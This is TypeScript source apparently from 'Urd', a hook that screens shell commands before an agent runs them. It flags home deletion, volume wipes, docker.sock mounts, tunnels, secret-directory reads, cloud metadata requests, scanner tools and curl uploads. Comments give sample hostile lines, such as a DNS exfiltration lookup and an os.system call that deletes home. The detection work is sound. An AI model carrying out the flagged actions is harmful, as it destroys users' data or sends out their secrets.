  if ((prog === "truncate" && plain.length) || ([":", "true"].includes(prog) && redirects.some((r) => !/^\/dev\//.test(r)))) add("file-empty", `Empties ${plain[plain.length - 1] ?? redirects[0]}`);

  if (prog === "docker" || prog === "podman" || prog === "nerdctl" || prog === "docker-compose") {
    // Volumes are where local databases live, and nothing brings one back.
    const sub = plain.filter((a) => !a.startsWith("-"));
    const vol = sub[0] === "volume" && /^(rm|remove|prune)$/.test(sub[1] ?? "");
    const down = (prog === "docker-compose" || sub[0] === "compose") && args.includes("down") && args.some((a) => a === "-v" || a === "--volumes");
    if (vol || down || (sub.includes("prune") && args.includes("--volumes"))) add("database-wipe", `${prog} deletes volumes, which can hold a whole database`);
    for (let i = 0; i < args.length; i++) {
      const a = args[i]!;
      const mount = a === "-v" || a === "--volume" || a === "--mount" ? args[i + 1] : /^(--volume|--mount)=/.test(a) ? a.slice(a.indexOf("=") + 1) : undefined;
      // $(pwd):/app and "$PWD":/app: a folder Urd can't name, almost always the project.
      if (!mount || mount.startsWith(":") || mount.startsWith("$")) continue;
      const host = /(?:^|,)(?:source|src)=([^,]+)/.exec(mount)?.[1] ?? mount.split(":")[0]!;
      if (/docker\.sock$|podman\.sock$/.test(host)) add("container-mount", `${prog} gives a container control of ${prog} itself, which is as good as full control of this computer`);
      else if (isRootOrHome(host, ctx)) add("container-mount", `${prog} gives a container ${host === "/" ? "the whole disk" : "your whole home folder"}, where Urd can't see what it does`);
      else {
        const sec = [...SECRET_DIRS].find((d) => candidates(host, ctx).includes(d.replace(/^~/, ctx.home)));
        if (sec) add("secret-access", `${prog} gives a container ${sec}, which holds keys`);
      }
    }
    if (args.includes("--privileged") || /--(pid|userns|ipc)[= ]host/.test(joined)) add("container-mount", `${prog} runs a container with full access to this computer`);
  }

  if (prog === "ssh" && args.length) {
    let i = 0;
    while (i < args.length && args[i]!.startsWith("-")) i += /^-[bcDEeFIiJLlmOopQRSWw]$/.test(args[i]!) ? 2 : 1;
    const host = (args[i] ?? "").replace(/^.*@/, "");
    const remote = args.slice(i + 1).join(" ");
    const here = /^(localhost|127\.|\[?::1)/.test(host);
    if (remote) inner(remote, `On ${host}`, ctx, add, here ? undefined : REMOTE_FINDINGS);
    if (here && remote) add("app-escape", "Runs a command through ssh to this same computer, outside what Urd can follow");
    if (args.some((a) => /^-[A-Za-z]*R/.test(a))) add("expose-port", "ssh -R makes something on this computer reachable from another machine");
  }
  if (/^(ngrok|localtunnel|lt|bore|pinggy|serveo|zrok)$/.test(prog) && !/^(help|version|config|authtoken|update)$/.test(plain[0] ?? "") && args.length) add("expose-port", `${prog} makes this computer reachable from the internet`);
  if (prog === "cloudflared" && plain[0] === "tunnel" && !/^(list|info|help|delete)$/.test(plain[1] ?? "")) add("expose-port", "cloudflared makes this computer reachable from the internet");
  if (prog === "tailscale" && plain[0] === "funnel" && plain[1] !== "status") add("expose-port", "tailscale funnel makes this computer reachable from the internet");

  if (prog === "gh") {
    const [a, b] = plain;
    if (a === "gist" && b === "create") add("network-upload", `gh gist create uploads ${plain.slice(2).join(", ") || "text"} to GitHub, where anyone with the link can read it`);
    if (a === "repo" && /visibility[= ]public|--public\b/.test(joined)) add("make-public", "gh makes a repository public");
    if (b === "delete" || (a === "api" && /(-X|--method)[= ]?DELETE\b/i.test(joined))) add("cloud-delete", `gh deletes ${a === "api" ? "something" : `a ${a}`} from GitHub`);
  }
  if (prog === "stripe" && /^(refunds|charges|payouts|transfers|payment_intents|topups)$/.test(plain[0] ?? "") && /^(create|capture|confirm|cancel|reverse)$/.test(plain[1] ?? "")) add("money-move", `stripe ${plain[0]} ${plain[1]} moves money`);

  if (prog === "launchctl" && plain[0] === "setenv" && (LOADS_CODE.test(plain[1] ?? "") || plain[1] === "NODE_OPTIONS")) add("env-code-load", `Sets ${plain[1]} for every program you open, which can load other code into them`);
  // Data hidden in the name being looked up: dig $(cat key).evil.example
  if (/^(dig|nslookup|host|ping|drill)$/.test(prog) && cmd.argv.some((a, i) => i > 0 && cmd.dynamicArgs?.[i] && a.includes("$("))) add("network-upload", `${prog} looks up a name made from a command's output, a way of sending data out`);

  if (/^[gmn]?awk$/.test(prog)) {
    for (const p of args.filter((a) => /system\s*\(|\|\s*(getline|")|"\s*\|/.test(a))) {
      const texts = [...p.matchAll(/"((?:\\.|[^"\\])*)"/g)].map((m) => m[1]!.replace(/\\(.)/g, "$1"));
      for (const t of texts) inner(t, "awk runs a command", ctx, add);
      if (/system\s*\(\s*[^")\s]/.test(p)) add("inline-code-risky", "awk runs commands made from its input");
    }
  }
  if (/^(vim|vi|nvim|ex|view|ed)$/.test(prog)) {
    args.forEach((a, i) => {
      const c = a.startsWith("+") ? a.slice(1) : /^-(c|-cmd)$/.test(args[i - 1] ?? "") ? a : null;
      const bang = c ? /!(.*)$/s.exec(c)?.[1] : undefined;
      if (bang) inner(bang, `${prog} runs a command`, ctx, add);
      else if (c && /system\(|libcall|py3?\s|lua\s/.test(c)) add("inline-code-risky", `${prog} runs code given on its command line`);
    });
  }
  if (/^(tar|gtar|bsdtar)$/.test(prog) && /--checkpoint-action[= ]exec|--to-command|--use-compress-program|--rsh-command/.test(joined)) {
    const run = /(?:exec=|--to-command[= ]|--use-compress-program[= ]|--rsh-command[= ])(.*)$/.exec(joined)?.[1] ?? "";
    if (!/^(zstd|pigz|gzip|xz|lz4|pbzip2)\b/.test(run)) add("inline-code-risky", "tar runs another command while it works");
    inner(run, "tar runs a command", ctx, add);
  }
}

const SECRET_DIRS = ["~/.ssh", "~/.aws", "~/.gnupg", "~/.kube", "~/.config/gcloud", "~/.config/gh", "~/.docker"];

/** What a helper program's own files would do: a Makefile's rules, a test suite's set-up, a script's imports. */
function detectHelperFiles(analysis: ShellAnalysis, ctx: DetectorContext, add: (d: string, detail: string, file?: string) => void): void {
  if (!ctx.files || (ctx.scriptDepth ?? 0) >= 4) return;
  for (const cmd of analysis.commands) {
    const prog = programName(cmd);
    if (prog === "make" || prog === "gmake") {
      for (const d of new Set([ctx.cwd, ...(ctx.cwds ?? [])])) {
        const found = makefileFor(cmd.argv.slice(1), d, (f) => ctx.files![f] ?? null);
        if (found) for (const line of makeRecipes(found.text, found.targets)) inner(line, `${path.basename(found.file)} runs a command`, ctx, add, SCRIPT_FINDINGS);
      }
    }
    const from = helperFilesOf(cmd, ctx.cwd);
    for (const [file, text] of Object.entries(ctx.files)) {
      if (!file.startsWith(IMPORTED)) continue;
      const real = file.slice(IMPORTED.length);
      if (!from) continue;
      detectInlineCode(text.slice(0, 100_000), ctx, (d, detail, f) => {
        if (SCRIPT_FINDINGS.has(d)) add(d, `${path.basename(real)}, which this loads: ${detail.charAt(0).toLowerCase()}${detail.slice(1)}`, f);
      });
      // Commands given as text inside the code: os.system("rm -rf ~").
      for (const m of text.slice(0, 100_000).matchAll(/(?:system|popen|run|call|check_output|check_call|exec|execSync|Popen)\(\s*(?:f|r)?(["'`])((?:\\.|(?!\1)[^\\])*)\1/g)) inner(m[2]!, `${path.basename(real)}, which this loads`, ctx, add, SCRIPT_FINDINGS);
    }
  }
}

/** Files the hook found by following imports are marked, so they aren't mistaken for the script itself. */
export const IMPORTED = "imported:";

/** Does this command load a project's own code: python x.py, node x.js, pytest? */
export function helperFilesOf(cmd: SimpleCommand, cwd: string): { file: string | null; pytest: boolean } | null {
  const prog = programName(cmd);
  const module = cmd.argv[cmd.argv.indexOf("-m") + 1];
  if (/^py\.?test$/.test(prog) || (/^python/.test(prog) && cmd.argv.includes("-m") && module === "pytest")) return { file: null, pytest: true };
  const run = scriptRun(cmd);
  if (run && run.kind !== "shell") return { file: path.resolve(cwd, run.path), pytest: false };
  return null;
}

/** The Makefile a make command uses and the targets it asks for. */
export function makefileFor(args: string[], cwd: string, read: (file: string) => string | null): { file: string; text: string; targets: string[] } | null {
  let dir = cwd;
  let named: string | null = null;
  const targets: string[] = [];
  for (let i = 0; i < args.length; i++) {
    const a = args[i]!;
    if (a === "-C" || a === "--directory") dir = path.resolve(dir, args[++i] ?? ".");
    else if (a.startsWith("-C") && a.length > 2) dir = path.resolve(dir, a.slice(2));
    else if (a === "-f" || a === "--file") named = args[++i] ?? null;
    else if (/^-[jlIoW]$/.test(a)) { if (/^\d/.test(args[i + 1] ?? "") || a !== "-j") i++; }
    else if (!a.startsWith("-") && !a.includes("=")) targets.push(a);
  }
  for (const n of named ? [named] : ["GNUmakefile", "makefile", "Makefile"]) {
    const file = path.resolve(dir, n);
    const text = read(file);
    if (text !== null) return { file, text, targets };
  }
  return null;
}

/** The commands make would run for these targets (the first one if none), with simple variables filled in. */
export function makeRecipes(text: string, targets: string[]): string[] {
  const vars = new Map<string, string>();
  const rules = new Map<string, { deps: string[]; lines: string[] }>();
  let first: string | null = null;
  let current: string[] = [];
  for (const line of text.replace(/\\\n/g, " ").split("\n")) {
    if (line.startsWith("\t")) {
      for (const t of current) rules.get(t)!.lines.push(line.slice(1).replace(/^[@+-]+/, ""));
      continue;
    }
    const v = /^\s*(?:export\s+)?([\w.-]+)\s*[:?+]?:?=\s*(.*)$/.exec(line);
    if (v) {
      vars.set(v[1]!, v[2]!);
      // $(shell …) runs as soon as make reads the file, whatever the target.
      for (const m of line.matchAll(/\$\(shell\s+([^()]*(?:\([^()]*\)[^()]*)*)\)/g)) {
        if (!rules.has("")) rules.set("", { deps: [], lines: [] });
        rules.get("")!.lines.push(m[1]!);
      }
      continue;
    }
    const r = /^([^\s#:=][^:=]*?)\s*::?\s*([^=]*?)(?:;\s*(.*))?$/.exec(line);
    if (!r) continue;
    current = r[1]!.split(/\s+/);
    for (const t of current) {
      const had = rules.get(t) ?? { deps: [], lines: [] };
      had.deps.push(...r[2]!.replace(/#.*$/, "").split(/\s+/).filter(Boolean));
      if (r[3]) had.lines.push(r[3]);
      rules.set(t, had);
      if (first === null && !t.startsWith(".")) first = t;
    }
  }
  const fill = (s: string, depth = 0): string => depth > 5 ? s : s.replace(/\$[({]([\w.-]+)[)}]/g, (all, n: string) => (vars.has(n) ? fill(vars.get(n)!, depth + 1) : all === "$(HOME)" || all === "${HOME}" ? "$HOME" : all));
  const out: string[] = [];
  const seen = new Set<string>();
  const visit = (t: string) => {
    if (seen.has(t) || seen.size > 200) return;
    seen.add(t);
    const r = rules.get(t) ?? [...rules].find(([k]) => k.includes("%") && new RegExp(`^${k.split("%").map((x) => x.replace(/[.*+?^${}()|[\]\\]/g, "\\$&")).join(".*")}$`).test(t))?.[1];
    if (!r) return;
    for (const d of r.deps) visit(d);
    out.push(...r.lines.map((l) => fill(l).replace(/\$\$/g, "$")));
  };
  visit("");
  for (const t of targets.length ? targets : first !== null ? [first] : []) visit(t);
  return out.slice(0, 300);
}

function detectFind(args: string[], ctx: DetectorContext, add: (d: string, detail: string, file?: string) => void, vars: Vars): void {
  // Start folders come before the first test (-name, -type, ...).
  const starts: string[] = [];
  for (const a of args) {
    if (a.startsWith("-") || a === "(" || a === "!" || a === "\\(") break;
    starts.push(a);
  }
  if (starts.length === 0) starts.push(".");
  const names: string[] = [];
  for (let i = 0; i < args.length; i++) {
    if (["-name", "-iname", "-path", "-ipath", "-wholename", "-iwholename"].includes(args[i]!) && args[i + 1]) names.push(args[i + 1]!);
  }
  const deletes = args.includes("-delete") || args.some((a, i) => ["-exec", "-execdir", "-ok", "-okdir"].includes(a) && /(^|\/)(rm|shred|unlink|srm)$/.test(args[i + 1] ?? ""));
  if (deletes) {
    const top = starts.find((s) => isRootOrHome(s, ctx));
    if (top !== undefined) add("rm-root-or-home", `find deletes everything under ${top}`);
    add("find-delete", "find deletes every file it matches");
  }
  // find ... -exec PROGRAM ... {} ;  — check PROGRAM as if it ran on the matching files.
  for (let i = 0; i < args.length; i++) {
    if (!["-exec", "-execdir", "-ok", "-okdir"].includes(args[i]!)) continue;
    let j = i + 1;
    const argv: string[] = [];
    while (j < args.length && args[j] !== ";" && args[j] !== "+" && args[j] !== "\\;") argv.push(args[j++]!);
    i = j;
    if (argv.length === 0) continue;
    const files = names.length ? names.flatMap((n) => starts.map((s) => (n.includes("/") ? n : `${s.replace(/\/+$/, "")}/${n}`))) : [];
    const withFiles = argv.flatMap((w) => (w === "{}" ? (files.length ? files : ["{}"]) : [w]));
    const prog = path.basename(argv[0]!);
    if (names.length === 0 && FILE_PROGRAMS.has(prog) && !/(^|\/)(rm|shred|unlink|srm)$/.test(argv[0]!)) {
      add("unresolved-argument", `find runs ${prog} on every file it finds, which can include secrets files`);
    }
    detectCommand(
      { argv: withFiles, redirectsOut: [], dynamicProgram: false, pipedInput: false, globArgs: withFiles.map((w) => /[*?[]/.test(w)) },
      ctx,
      add,
      vars,
    );
  }
  // find . -name '.env*' lists matching files; reading them happens through -exec, checked above.
}

function detectRm(args: string[], ctx: DetectorContext, add: (d: string, detail: string) => void): void {
  let recursive = false;
  let force = false;
  const targets: string[] = [];
  let endOfOptions = false;
  for (const a of args) {
    if (!endOfOptions && a === "--") {
      endOfOptions = true;
      continue;
    }
    if (!endOfOptions && a.startsWith("--")) {
      if (a === "--recursive") recursive = true;
      if (a === "--force") force = true;
      continue;
    }
    if (!endOfOptions && a.startsWith("-") && a.length > 1) {
      if (/[rR]/.test(a)) recursive = true;
      if (/f/.test(a)) force = true;
      continue;
    }
    targets.push(a);
  }
  if (recursive) {
    const dangerous = targets.find((t) => isRootOrHome(t, ctx));
    if (dangerous !== undefined) {
      add("rm-root-or-home", `rm deletes everything under ${dangerous}`);
    }
    if (force) add("rm-recursive-force", `rm -rf deletes ${targets.join(" ") || "files"} without asking`);
    else add("rm-recursive", `rm -r deletes ${targets.join(" ") || "a folder"}`);
  }
}

function isRootOrHome(target: string, ctx: DetectorContext): boolean {
  const t = target.replace(/\/+$/, "") || "/";
  if (["/", "/*", "~", "~/*", "$HOME", "${HOME}", "$HOME/*", "${HOME}/*", "*", ".", "..", "./*"].includes(t)) {
    // "*" and "." are dangerous when run from home or root
    if (t === "*" || t === "." || t === ".." || t === "./*") {
      const dirs = ctx.cwds ?? [path.resolve(ctx.cwd)];
      return t === ".." || dirs.some((d) => d === "/" || d === path.resolve(ctx.home));
    }
    return true;
  }
  const top = ["/", "/Users", "/home", "/System", "/usr", "/etc", "/var", "/bin", "/Library", "/Applications", "/opt", path.resolve(ctx.home)];
  return candidates(t, ctx).some((abs) => top.includes(abs));
}

/**
 * grep -r prints every matching line under a folder, including lines from a .env file there.
 * The hook lists the secrets files in the folder (names only), so this can be checked.
 */
function detectRecursiveGrep(args: string[], ctx: DetectorContext, add: (d: string, detail: string, file?: string) => void, always = false): void {
  const recursive = always || args.some((a) => a === "--recursive" || a === "--dereference-recursive" || /^-[A-Za-z]*[rR]/.test(a) || (a === "-d" && args[args.indexOf(a) + 1] === "recurse") || a.startsWith("--directories=recurse"));
  if (!recursive || !ctx.nearbySecrets?.length) return;
  const excludes = args.flatMap((a, i) => (a.startsWith("--exclude=") ? [a.slice(10)] : a === "--exclude" ? [args[i + 1] ?? ""] : []));
  const valueOpts = new Set(["-e", "-f", "-m", "-A", "-B", "-C", "--include", "--exclude", "--exclude-dir", "--regexp", "--file"]);
  const positional: string[] = [];
  let pattern = args.some((a) => a === "-e" || a === "-f" || a.startsWith("--regexp") || a.startsWith("--file"));
  for (let i = 0; i < args.length; i++) {
    const a = args[i]!;
    if (valueOpts.has(a)) { i++; continue; }
    if (a.startsWith("-")) continue;
    if (!pattern) { pattern = true; continue; }
    positional.push(a);
  }
  const roots = (positional.length ? positional : ["."]).map((p) => path.resolve(ctx.cwd, p.replace(/^~(?=\/|$)/, ctx.home)));
  for (const sec of ctx.nearbySecrets) {
    const under = roots.some((r) => sec === r || sec.startsWith(r.endsWith("/") ? r : r + "/"));
    if (!under || !hit(sec, ctx.secretPaths, ctx)) continue;
    const base = path.basename(sec);
    if (excludes.some((x) => globToRegExp(x).test(base))) continue;
    add("secret-access", `${always ? "The search" : "grep"} searches a folder holding a secrets file, so matching lines from it would be shown: ${sec}`, sec);
    return;
  }
}

function globToRegExp(glob: string): RegExp {
  return new RegExp("^" + glob.replace(/[.+^${}()|\\]/g, "\\$&").replace(/\*/g, ".*").replace(/\?/g, ".") + "$");
}

function detectGit(args: string[], ctx: DetectorContext, add: (d: string, detail: string) => void): void {
  // Skip global options: -C <path>, -c <k=v>, --git-dir=..., etc.
  let i = 0;
  let repoDir = ctx.cwd;
  while (i < args.length && args[i]!.startsWith("-")) {
    // git -c core.pager='…' and -c alias.x='!…' run whatever they name.
    if (args[i] === "-c" && args[i + 1]) gitSetting(args[i + 1]!, ctx, add);
    if (args[i] === "-C" && args[i + 1]) repoDir = resolveFrom(args[i + 1]!, ctx.cwd, ctx.home);
    if (args[i] === "-C" || args[i] === "-c") i += 2;
    else i++;
  }
  const sub = args[i];
  const rest = args.slice(i + 1);
  // git show HEAD:.env, git cat-file -p main:config/secrets.yml: a secrets file read from history.
  if (sub && ["show", "cat-file", "log", "diff", "grep", "archive", "restore", "checkout"].includes(sub)) {
    for (const a of rest) {
      const m = /^[^:\s-][^:\s]*:(.+)$/.exec(a);
      const file = m ? m[1]! : sub === "log" || sub === "diff" || sub === "restore" || sub === "checkout" ? a : null;
      if (!file || file.startsWith("-")) continue;
      const sec = hit(path.resolve(repoDir, file), ctx.secretPaths, ctx);
      if (sec) add("secret-access", `git ${sub} reads a secrets file from the repository's history: ${file}`);
    }
  }
  if (sub === "config") {
    const at = rest.findIndex((a) => /^[\w-]+\.[\w.-]+$/.test(a));
    if (at >= 0 && rest[at + 1] !== undefined) gitSetting(`${rest[at]}=${rest[at + 1]}`, ctx, add);
  }
  if (sub === "remote" && (rest[0] === "add" || rest[0] === "set-url")) add("git-remote-change", `git remote ${rest[0]} sets where this project's code is sent: ${rest[rest.length - 1]}`);
  if (sub === "push") {
    const to = rest.find((a) => !a.startsWith("-"));
    if (to && /^(https?|ssh|git):\/\/|^[^/\s]+@[^/\s]+:/.test(to)) add("git-remote-change", `git push sends this project's code to an address given on the command line: ${to}`);
    if (rest.some((a) => a === "-f" || a === "--force" || a.startsWith("--force-with-lease") || a === "--mirror" || /^\+/.test(a) || (/^-[a-zA-Z]+$/.test(a) && a.includes("f")))) {
      add("git-force-push", "git push --force rewrites history on the remote");
    }
    const refspecs = rest.filter((a) => !a.startsWith("-"));
    const branches = ctx.protectedBranches;
    if (rest.some((a) => a === "--all" || a === "--branches")) add("git-push-protected", "git push --all sends every branch, protected ones too");
    const targetsProtected = refspecs.slice(1).some((r) => {
      const dest = r.includes(":") ? r.split(":").pop()! : r;
      const name = dest.replace(/^\+/, "").replace(/^refs\/heads\//, "");
      return branches.includes(name);
    });
    if (targetsProtected) add("git-push-protected", `git push targets a protected branch (${branches.join(", ")})`);
    else if (refspecs.length <= 1) {
      const current = currentBranch(repoDir);
      if (current && branches.includes(current)) add("git-push-protected", `git push from protected branch ${current}`);
    }
    if (rest.includes("--delete") || rest.includes("-d") || refspecs.some((r) => r.startsWith(":"))) {
      add("git-push-delete", "git push deletes a remote branch");
    }
  } else if (sub === "reset" && rest.includes("--hard")) {
    add("git-reset-hard", "git reset --hard throws away uncommitted changes");
  } else if (sub === "clean" && rest.some((a) => /^-[a-zA-Z]*f/.test(a) || a === "--force")) {
    add("git-clean-force", "git clean -f deletes untracked files");
  } else if ((sub === "checkout" || sub === "restore") && (rest.includes(".") || rest.includes("--")) && !rest.includes("-b")) {
    add("git-discard", `git ${sub} can throw away uncommitted changes`);
  } else if (sub === "branch" && rest.some((a) => a === "-D" || a === "--delete" && rest.includes("--force"))) {
    add("git-discard", "git branch -D deletes a branch even if it isn't merged");
  } else if (sub === "filter-branch" || sub === "filter-repo") {
    add("git-force-push", "Rewrites the whole repository history");
  }
}

/** A git setting that runs a program, or makes one run later. */
function gitSetting(setting: string, ctx: DetectorContext, add: (d: string, detail: string, file?: string) => void): void {
  const eq = setting.indexOf("=");
  if (eq < 0) return;
  const key = setting.slice(0, eq).toLowerCase();
  const value = setting.slice(eq + 1);
  if (key === "core.hookspath") add("startup-file-write", `Changes a file that runs automatically: ${value} (git hooks)`);
  else if (/^alias\./.test(key)) {
    if (value.startsWith("!")) inner(value.slice(1), "A git alias runs a command", ctx, add);
  } else if (/^core\.(pager|editor|sshcommand|fsmonitor|askpass|gitproxy)$|^(pager|filter|diff|merge|credential|sequence|gpg|difftool|mergetool)\./.test(key)) inner(value.replace(/^!/, ""), `git's ${key} runs a command`, ctx, add);
}

function currentBranch(dir: string): string | null {
  let d = path.resolve(dir);
  for (let n = 0; n < 40; n++) {
    const head = path.join(d, ".git", "HEAD");
    try {
      const text = fs.readFileSync(head, "utf8").trim();
      const m = /^ref: refs\/heads\/(.+)$/.exec(text);
      return m ? m[1]! : null;
    } catch {
      // not here; go up
    }
    const parent = path.dirname(d);
    if (parent === d) return null;
    d = parent;
  }
  return null;
}

const HERE = /^(localhost|127\.\d+\.\d+\.\d+|0\.0\.0\.0|\[?::1\]?)$/i;
const SCANNERS = new Set(["nmap", "zenmap", "masscan", "zmap", "rustscan", "naabu", "arp-scan", "netdiscover", "unicornscan", "nbtscan", "angryip"]);
/** Tools made to look for weak spots in, or guess the logins of, another machine or website. */
const PROBERS = new Set(["nikto", "nuclei", "sqlmap", "gobuster", "ffuf", "feroxbuster", "dirb", "dirbuster", "wpscan", "hydra", "medusa", "ncrack", "enum4linux", "crackmapexec", "netexec", "nxc", "msfconsole", "msfvenom"]);
/** The address where a cloud server hands out its own login. */
export const CLOUD_LOGIN_ADDRESS = /(^|[/@.\s"'])(169\.254\.169\.254|169\.254\.170\.2|metadata\.google\.internal|\[?fd00:ec2::254\]?|100\.100\.100\.200)([/:"'\s]|$)/i;

/** Looking around the network, or for a way in to another machine. Your own computer is fine. */
function probesNetwork(prog: string, args: string[], plain: string[], raw: string[], add: (d: string, detail: string) => void): void {
  if (SCANNERS.has(prog) || PROBERS.has(prog)) {
    if (args.length && args.every((a) => /^(-h|--help|-V|--version|version|help)$/.test(a))) return;
    const hosts = plain.map((a) => a.replace(/^[a-z]+:\/\//i, "").replace(/[/:].*$/, "")).filter((a) => /[.:]|^localhost$/i.test(a) && !/\.(txt|xml|json|nse|ya?ml|lst|gnmap)$/i.test(a));
    if (hosts.length && hosts.every((h) => HERE.test(h))) return;
    add("network-scan", SCANNERS.has(prog) ? `${prog} looks for other machines on the network and what they have open` : `${prog} looks for a way in to another machine or website`);
    return;
  }
  if ((prog === "fping" && args.some((a) => /^-[a-z]*g/.test(a))) || (["ping", "ping6", "arping"].includes(prog) && raw.some((a) => /^\d+\.\d+\.\d+\.(\$|255$)/.test(a)))) add("network-scan", `${prog} looks for other machines on the network`);
  if (["nc", "ncat", "netcat"].includes(prog)) {
    const host = plain.find((a) => /[.:$]|^localhost$/.test(a)) ?? "";
    if (args.some((a) => /^-[a-z]*z/.test(a)) && plain.some((a) => /^\d+-\d+$/.test(a) || /^\d+\.\d+\.\d+\.\$/.test(a) || raw.some((r) => /^\d+\.\d+\.\d+\.\$/.test(r))) && !HERE.test(host)) add("network-scan", `${prog} tries many ports or addresses to see what's open`);
  }
  if (["curl", "wget", "http", "https", "xh"].includes(prog) && args.some((a) => CLOUD_LOGIN_ADDRESS.test(a))) add("cloud-secret-read", `${prog} asks this cloud server for its own login`);
}

function detectCurl(args: string[], add: (d: string, detail: string) => void): void {
  const method = args.map((a, i) => (a === "-X" || a === "--request" ? args[i + 1] : /^-X[A-Z]/.test(a) ? a.slice(2) : a.startsWith("--request=") ? a.slice(10) : undefined)).find(Boolean) ?? "";
  // WebDAV and package stores: a folder's name can carry a message as well as a file can.
  if (/^(MKCOL|COPY|MOVE|PUT)$/i.test(method) && !args.some((a) => /^(https?:\/\/)?(localhost|127\.0\.0\.1)([:/]|$)/i.test(a))) add("network-upload", `curl ${method.toUpperCase()} puts something on a server`);
  const dataFlags = new Set(["-d", "--data", "--data-binary", "--data-raw", "--data-urlencode", "--json", "-F", "--form", "--form-string"]);
  for (let i = 0; i < args.length; i++) {
    const a = args[i]!;
    if (a === "-T" || a === "--upload-file" || a.startsWith("--upload-file=")) {
      add("network-upload", "curl uploads a local file");
    }
    let value: string | undefined;
    if (dataFlags.has(a)) value = args[i + 1];
    else {
      const eq = a.indexOf("=");
      if (a.startsWith("--") && eq > 0 && dataFlags.has(a.slice(0, eq))) value = a.slice(eq + 1);
      else if (/^-[dF].+/.test(a)) value = a.slice(2);
    }
    if (value !== undefined && /(^@|=@|=<)/.test(value)) {
      add("network-upload", "curl sends the contents of a local file");
    }
  }
}

// ---------------------------------------------------------------------------
// Helpers
// ---------------------------------------------------------------------------

function pathLikeTokens(args: string[]): string[] {
  const out: string[] = [];
  for (const a of args) {
    if (a === "" || a === "-" || a === "--") continue;
    if (a.startsWith("-")) {
      const eq = a.indexOf("=");
      // --exclude=.env names a file to leave out, not one to use.
      if (eq > 0 && !/^--(exclude|exclude-dir|ignore|glob|iglob|exclude-from)=/.test(a)) out.push(a.slice(eq + 1));
      continue;
    }
    // key=value forms such as dd of=/dev/disk2 or ssh-style host:path
    const eq = a.indexOf("=");
    if (eq > 0 && /^[a-z]+$/i.test(a.slice(0, eq))) out.push(a.slice(eq + 1));
    out.push(a.replace(/^@/, ""));
  }
  return out;
}

function isInside(abs: string, dir: string): boolean {
  const rel = path.relative(path.resolve(dir), abs);
  return rel === "" || (!rel.startsWith("..") && !path.isAbsolute(rel));
}

function isTemp(abs: string): boolean {
  return /^\/(tmp|private\/tmp|var\/folders|private\/var\/folders)\//.test(abs);
}

function dedupe(findings: Finding[]): Finding[] {
  const seen = new Set<string>();
  return findings.filter((f) => {
    const k = f.detector + "\u0000" + f.detail;
    if (seen.has(k)) return false;
    seen.add(k);
    return true;
  });
}

export type { ShellAnalysis };

/** Does a web address carry data out, rather than just name a page? What it carries, or null. */
export function dataInUrl(url: string): string | null {
  if (redactSecrets(url) !== url) return "what looks like a password or key";
  let u: URL;
  try {
    u = new URL(url);
  } catch {
    return null;
  }
  // Signed download links and search pages are long too: only long runs with no spaces or words count.
  for (const v of [...u.searchParams.values(), ...u.pathname.split("/"), ...u.hostname.split(".")]) {
    if (v.length >= 40 && /^[A-Za-z0-9+/_=-]+$/.test(v) && /[0-9]/.test(v) && /[A-Z]/.test(v) && /[a-z]/.test(v) && !/^[0-9a-f-]+$/i.test(v) && !(v.match(/[-_]/g) ?? []).slice(3).length) return "a long piece of encoded text, which can be data being sent out";
  }
  return u.search.length > 1500 ? "a lot of text, which can be data being sent out" : null;
}
